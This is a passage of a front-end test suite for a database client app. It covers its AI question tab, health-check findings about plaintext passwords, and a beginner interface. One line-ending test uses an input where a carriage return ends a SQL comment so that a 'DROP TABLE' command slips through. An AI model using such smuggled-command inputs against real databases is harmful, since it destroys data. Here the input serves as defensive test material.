    expect(m.lineEnds("UPDATE t -- x\r; DROP TABLE t\r\nSELECT 1")).toBe("UPDATE t -- x\n; DROP TABLE t\nSELECT 1");
  });

  it("ask tab: choosing a database, AI errors, next steps, stopped, cut results, history writes, overview notices", async () => {
    const m = await import("@/components/qa/QaTabView");
    const { renderToStaticMarkup: html } = await import("react-dom/server");
    const appInfo = { name: "DBCubby", drivers: [{ kind: "mongodb", name: "mongodb", systemDatabases: ["admin", "config", "local"] }, { kind: "postgres", name: "postgres", systemDatabases: [] }] } as never;
    const mongo = { id: "n114_mg", name: "n114 mongo", kind: "mongodb" } as never;
    const pgc = { id: "n114_pg5", name: "n114 pg", kind: "postgres", database: "n114shop" } as never;

    // 重要-A: never expanded (no list): the connection's own database is asked about.
    expect(m.qaDatabase(pgc, null, null, undefined, appInfo)).toEqual({ db: "n114shop", choices: ["n114shop"] });
    // Mongo with several databases and none of its own: nothing chosen, system databases left out.
    const many = ["admin", "config", "local", "n114a", "n114b"];
    expect(m.qaDatabase(mongo, null, null, many, appInfo)).toEqual({ db: null, choices: ["n114a", "n114b"] });
    expect(m.qaDatabase({ ...(mongo as object), database: "n114b" } as never, null, null, many, appInfo).db).toBe("n114b");
    expect(m.qaDatabase(mongo, "n114a", null, many, appInfo).db).toBe("n114a");
    // The picker as first shown: the empty "choose" item is the selected one, not the first database.
    useConnections.setState({ appInfo, configs: [mongo], databases: { n114_mg: many }, status: {} } as never);
    const tab = { id: "q5", kind: "qa", title: "", connId: "n114_mg", sessionId: null, error: null, database: null, prefill: null, prefillNonce: 0, busy: false, status: null };
    const page = html(<m.default tab={tab as never} active />);
    const select = /<select[^>]*>([\s\S]*?)<\/select>/.exec(page)?.[1] ?? "";
    expect(select).toMatch(/^<option value="" disabled="" selected="">/);
    expect(select).not.toMatch(/>admin<|>config<|>local</);
    expect(select).toContain(">n114a<");
    check(<m.default tab={tab as never} active />);

    const info = { conn: { aiSeesResults: false, overviewSamples: false }, autoRun: true, production: false, kind: "postgres", source: "openAi", sourceError: null, send: "schema", claudeFound: true };
    const base = { id: "c5", at: 1, question: "n114 q", database: "d", parent: null, parentQuestion: null, corrected: false, requestId: null, asked: null, assumptions: [], sql: "select 1", editedSql: false, summary: "", emptySummary: "", run: null, outcome: "pending", error: null, estimate: null, aiMs: null, fromHistory: false, view: { show: false, spec: null } };
    const calls: string[] = [];
    const view = (patch: object) => (
      <m.CardView card={{ ...base, ...patch } as never} info={info as never} kind="postgres" isLast onRun={() => calls.push("run")} onForce={() => {}} onCancel={() => {}} onFollowUp={() => {}} onOpenInQuery={() => calls.push("open")} onView={() => {}} onEditSql={() => {}} onReask={() => {}} onRetry={() => calls.push("retry")} onNarrow={() => calls.push("narrow")} />
    );

    // The AI's side is not "the query failed"; no raw os error up front; Retry and AI Settings.
    const raw = "连不上 127.0.0.1:18411：Connection refused (os error 61)";
    const ai = check(view({ phase: "done", outcome: "error", sql: "", error: raw, errorCode: "AI_UNREACHABLE" }));
    shows(ai, /The AI gave no usable answer: Can’t reach the AI service/);
    shows(ai, /Retry/);
    shows(ai, /AI Settings/);
    shows(ai, /Details/);
    expect(ai).not.toContain("os error");
    expect(ai).not.toContain(tr("qa.errorHelp", { error: "" }).trim());
    for (const code of ["AI_UNREACHABLE", "AI_NETWORK", "AI_NO_RESPONSE", "AI_TIMEOUT", "AI_NOT_JSON", "AI_BAD_ANSWER", "AI_HTTP_500", "AI_HTTP_401", "AI_FAILED"]) {
      expect(m.isAiError(code)).toBe(true);
      expect(m.aiReason(code), code).toBeTruthy();
    }
    expect(m.aiReason("AI_HTTP_500")).toContain("500");
    expect(m.isAiError(null)).toBe(false);
    // The AI's own words (it declined, no key…) are shown as they are.
    shows(check(view({ phase: "done", outcome: "error", sql: "", error: "n114 the AI declined", errorCode: "AI_REFUSED" })), /The AI gave no usable answer: n114 the AI declined/);
    // A database error stays "the query failed".
    shows(check(view({ phase: "done", outcome: "error", error: "relation does not exist", errorCode: null })), /The query failed: relation does not exist/);

    // A timeout offers the next steps.
    const t = check(view({ phase: "done", outcome: "timeout", error: "The query ran over 3 seconds and was stopped" }));
    shows(t, /Try a Smaller Range/);
    shows(t, /Open in Query Tab/);

    // Stopped: run again (or ask again when there was no query yet), and follow up as usual.
    const stopped = check(view({ phase: "done", outcome: "cancelled" }));
    shows(stopped, /Run Again/);
    shows(stopped, /Follow Up/);
    shows(check(view({ phase: "done", outcome: "cancelled", sql: "" })), /Ask Again/);
    // Questions on their way when the view went away come back as stopped.
    const back = m.restoredCards([{ ...base, phase: "asking", requestId: "r" }, { ...base, id: "c6", phase: "done", outcome: "ok" }] as never);
    expect(back.map((c) => [c.phase, c.outcome, c.requestId])).toEqual([["done", "cancelled", null], ["done", "ok", null]]);

    // A cut result says how many are shown, not how many there are.
    const run = { runId: "r", columns: [{ name: "n", typeName: "int4", kind: "number" }], rows: [["1"], ["2"]], aiHidden: [false], truncated: true, bytesCapped: true, cellsCut: 0, elapsedMs: 1, estimate: null, maxRows: 1000 };
    const cut = check(view({ phase: "done", outcome: "ok", run }));
    shows(cut, /Showing the first 2 rows; there are more/);
    shows(cut, /First 2 rows shown/);
    expect(cut).not.toMatch(/Found 2 rows/);

    // A write reopened from the history says what it changes (read locally again).
    const hist = check(view({ phase: "done", outcome: "write", fromHistory: true, sql: "DELETE FROM users WHERE status = 'x'", write: { op: "delete", targets: ["users"], unknown: false, rows: null } }));
    shows(hist, /Deletes data: users/);
    expect(hist).not.toContain(tr("qa.writeUnknown"));
    // The rows weren't estimated again — not "can't estimate".
    shows(hist, /Rows affected: not estimated again/);
    expect(hist).not.toContain(tr("qa.writeNoEstimate"));
    const fresh = check(view({ phase: "answered", outcome: "write", sql: "DELETE FROM users", write: { op: "delete", targets: ["users"], unknown: false, rows: null } }));
    shows(fresh, /Rows affected: can’t estimate/);
    // The rows read, the filter not checked — an upper bound, said so.
    const upper = check(view({ phase: "answered", outcome: "write", sql: "DELETE FROM users", write: { op: "delete", targets: ["users"], unknown: false, rows: 5000, rowsUpper: true } }));
    shows(upper, /At most about 5,000 rows \(estimated\)/);
    const exact = check(view({ phase: "answered", outcome: "write", sql: "DELETE FROM users", write: { op: "delete", targets: ["users"], unknown: false, rows: 500, rowsUpper: false } }));
    shows(exact, /About 500 rows \(estimated\)/);
    expect(exact).not.toMatch(/At most/);

    // Escape puts back what it was; an emptied item is removed, not sent empty.
    const items = [{ text: "a" }, { text: "b" }];
    expect(m.finishEdit([{ text: "a2", edited: true }, { text: "b" }], 0, items[0], "cancel")).toEqual(items);
    expect(m.finishEdit([{ text: "  ", edited: true }, { text: "b" }], 0, items[0], "save")).toEqual([{ text: "b" }]);
    expect(m.finishEdit([{ text: "a2", edited: true }, { text: "b" }], 0, items[0], "save")).toEqual([{ text: "a2", edited: true }, { text: "b" }]);

    // Only what was done is green; "not saved" / "not changed" / "already there" are amber.
    const notices = m.saveNotices({ filled: 1, kept: ["customers"], unknown: [], toNotes: false, termOver: { length: 4259, limit: 4000, over: 259, appending: false }, alreadyInNotes: true });
    expect(notices.map((n) => n.warn)).toEqual([false, true, true, true]);
    expect(m.saveNotices({ filled: 0, kept: [], unknown: [], toNotes: true, termOver: null }).every((n) => !n.warn)).toBe(true);
    expect(m.exportTitle("sqlite", "n114 lite", "main")).toBe("n114 lite");
    expect(m.exportTitle("postgres", "n114 pg", "shop")).toBe("n114 pg · shop");
  });

  it("health check tab: intro, every kind of finding, not checked, OK, the fix preview", async () => {
    const { default: HealthTabView, FindingCard, NotCheckedList, OkList, Summary } = await import("@/components/health/HealthTabView");
    const { FixDialog } = await import("@/components/health/FixDialog");
    const { RUN } = await import("@/lib/__fixtures__/health");
    const { compare } = await import("@/lib/health");
    useConnections.setState({ configs: [{ ...pg, id: "n113_pg", name: "n113 pg" }] as never });
    shows(check(<HealthTabView tab={{ id: "h", kind: "health", title: "", connId: "n113_pg", sessionId: null, error: null, busy: false, status: null } as never} active />), /only reads your database/);
    const c = compare(RUN, null, null);
    shows(check(<Summary counts={c.counts} />), /dangers?/);
    for (const f of RUN.findings) {
      const text = check(<FindingCard f={f} run={RUN} fresh canFix onCopy={() => {}} onFix={() => {}} onIgnore={() => {}} connId="n113_pg" defaultOpen />);
      shows(text, /Copy for Your AI/);
    }
    shows(check(<NotCheckedList items={c.notChecked} />), /don’t count as OK/);
    shows(check(<OkList items={c.ok} defaultOpen />), /Local development database/);
    check(<FixDialog finding={RUN.findings[0]} run={RUN} connId="n113_pg" prod onClose={() => {}} />);
  });

  it("health check tab: groups with notes and N more, not-checked notes, last time's results, sampling progress", async () => {
    const { FindingGroup, NotCheckedList, ProgressBox, StaleList } = await import("@/components/health/HealthTabView");
    const pw = (t: string) => ({ check: "plaintext_password", level: "danger" as const, target: { schema: "public", table: t, column: "password" } });
    const items = Array.from({ length: 8 }, (_, i) => pw(`n113_t${i}`));
    const g = check(
      <FindingGroup items={items} check={{ check: "plaintext_password", status: "findings", checked: 300, total: 500, more: 37 }} first>
        {(f) => <div key={f.target.table}>{f.target.table}</div>}
      </FindingGroup>,
    );
    // The count has the ones not listed; the check's notes are next to its findings.
    shows(g, /Plain-text passwords? \(45\)|\(45\)/);
    shows(g, /37 more places aren’t listed/);
    shows(g, /300/);
    // The first five, the rest folded.
    shows(g, /n113_t4/);
    expect(g).not.toMatch(/n113_t5/);
    shows(g, /3 more, show/);
    // Not checked items also say what was and wasn't looked at.
    shows(check(<NotCheckedList items={[{ check: "plaintext_password", status: "notChecked", reason: "timeout", facts: { failed: 4 } }]} />), /4 columns couldn’t be sampled/);
    // Last time's results.
    shows(check(<StaleList at={1765000000000}><div>x</div></StaleList>), /Last time’s results/);
    // Sampling progress: which table or field of how many.
    shows(check(<ProgressBox progress={{ index: 9, total: 12, step: "sample", part: [3, 10] }} kind="postgres" />), /table 3 of 10/);
    shows(check(<ProgressBox progress={{ index: 3, total: 4, step: "sample", part: [2, 7] }} kind="mongodb" />), /field 2 of 7/);
    // The count once, as its own label; the notes after it are sentences.
    const partial = check(
      <FindingGroup items={[pw("n113_a")]} check={{ check: "plaintext_password", status: "findings", checked: 12, total: 15, notes: ["partial"], facts: { failed: 3 } }} first>
        {(f) => <div key={f.target.table}>{f.target.table}</div>}
      </FindingGroup>,
    );
    if (LANG === "en") expect(partial.match(/Checked/g)?.length).toBe(1);
    shows(partial, / Checked 12 of 15 +Part of it couldn’t be looked at.*3 columns couldn’t be sampled\. /);
    const single = check(
      <FindingGroup items={[pw("n113_b")]} check={{ check: "plaintext_password", status: "findings", checked: 2 }} first>
        {(f) => <div key={f.target.table}>{f.target.table}</div>}
      </FindingGroup>,
    );
    shows(single, / Checked 2 places +n113_b /);
  });

  it("新手界面 (1.15.0): first-run question, simple home, 更多功能, glossary, term, interface settings", async () => {
    const { useNovice } = await import("@/stores/novice");
    const { loadGlossary } = await import("./glossary");
    await loadGlossary(LANG);
    useConnections.setState({ loaded: true, configs: [] });
    useNovice.setState({ loaded: true, mode: "full", ask: true });
    const { EmptyState } = await import("@/components/tabs/EmptyState");
    const { FirstRunQuestion, default: SimpleHome } = await import("@/components/novice/SimpleHome");
    shows(check(<FirstRunQuestion />), /familiar with databases/i);
    useNovice.setState({ mode: "simple", ask: false });
    shows(check(<SimpleHome />), /Connect your project/i);
    check(<EmptyState />);
    const { default: MorePanel } = await import("@/components/novice/MorePanel");
    useNovice.setState({ moreOpen: true });
    check(<MorePanel />);
    const { default: GlossaryDialog } = await import("@/components/novice/GlossaryDialog");
    useNovice.setState({ glossaryOpen: { term: null } });
    shows(check(<GlossaryDialog />), /Primary key/);
    useNovice.setState({ glossaryOpen: { term: "foreignKey" } });
    check(<GlossaryDialog />);
    const { Term } = await import("@/components/novice/Term");
    check(<Term id="primaryKey">id</Term>);
    const { Sidebar } = await import("@/components/sidebar/Sidebar");
    shows(check(<Sidebar />), /More features/i);
    const { SettingsDialog } = await import("@/components/settings/SettingsDialog");
    useUi.setState({ settings: "general" } as never);
    for (const mode of ["simple", "full"] as const) {
      useNovice.setState({ mode });
      shows(check(<SettingsDialog />), /Simple/);
    }
    useUi.setState({ settings: null } as never);
    useNovice.setState({ moreOpen: false, glossaryOpen: null, mode: "full" });
  });

  it("新手界面 (1.15.0): plain-language errors (simple mode leads, full mode adds a line) and the confirmation summary", async () => {
    const { useNovice } = await import("@/stores/novice");
    const { ErrorPanel } = await import("@/components/tabs/ErrorPanel");
    withConn();
    const errs = [
      { kind: "query", message: 'duplicate key value violates unique constraint "n115_u"', code: "23505" },
      { kind: "query", message: "permission denied for table n115_t", code: "42501" },
      { kind: "connection", message: "Connection refused (os error 61)", code: null },
    ];
    for (const mode of ["simple", "full"] as const) {
      useNovice.setState({ mode, plainInFull: true });
      for (const e of errs) {
        const text = check(<ErrorPanel error={e as never} connId="n110_pg" />);
        if (mode === "simple") shows(text, /Details/);
      }
    }
    const { ConfirmHost, confirmProdWrite } = await import("@/components/ui/confirm");
    useNovice.setState({ mode: "simple" });
    void confirmProdWrite(true, "n115 update");
    await new Promise((r) => setTimeout(r, 0));
    shows(check(<ConfirmHost />), /production/i);
    useNovice.setState({ mode: "full" });
  });

  it("新手界面 (1.15.0): table tab in simple mode — read-only until Edit, names and raw values toggles", async () => {
    const { useNovice } = await import("@/stores/novice");
    const { TableTabView } = await import("@/components/tabs/TableTabView");
    withConn();
    useConnections.setState({ configs: [{ ...pg, environment: "dev" } as never] });
    const columns = ["id", "name"].map((name) => ({ name, typeName: "text", editor: "text", nullable: name !== "id", default: null, auto: name === "id", key: name === "id", readOnly: null, values: null }));
    const tab = {
      ...base, id: "n115_t", kind: "table", title: "n115_t", table: { database: "shop", schema: "public", name: "n115_t" }, sort: null, filter: "", page: 0, pageSize: 500,
      loading: false, result, totalRows: 2, meta: { kind: "table", columns, key: { kind: "primary", columns: ["id"] }, readOnly: null }, metaError: null, commitMode: "auto",
      tx: null, txBusy: false, txNotice: null, edits: { updates: {}, inserts: [], deletes: [] }, undo: [], redo: [], saving: false, saveError: null, saved: null,
    };
    useTabs.setState({ tabs: [tab as never], activeId: tab.id });
    useNovice.setState({ mode: "simple", editing: {} });
    shows(check(<TableTabView tab={tab as never} />), /Edit/);
    useNovice.setState({ editing: { n115_t: true } });
    shows(check(<TableTabView tab={tab as never} />), /Done editing/i);
    useNovice.setState({ mode: "full", editing: {} });
  });

  it("settings: AI and AI agent sections (loaded on demand)", async () => {
    const { default: AiSettings } = await import("@/components/ai/AiSettings");
    const { default: AgentSettings } = await import("@/components/agent/AgentSettings");
    check(<AiSettings />);
    check(<AgentSettings />);
  });
});
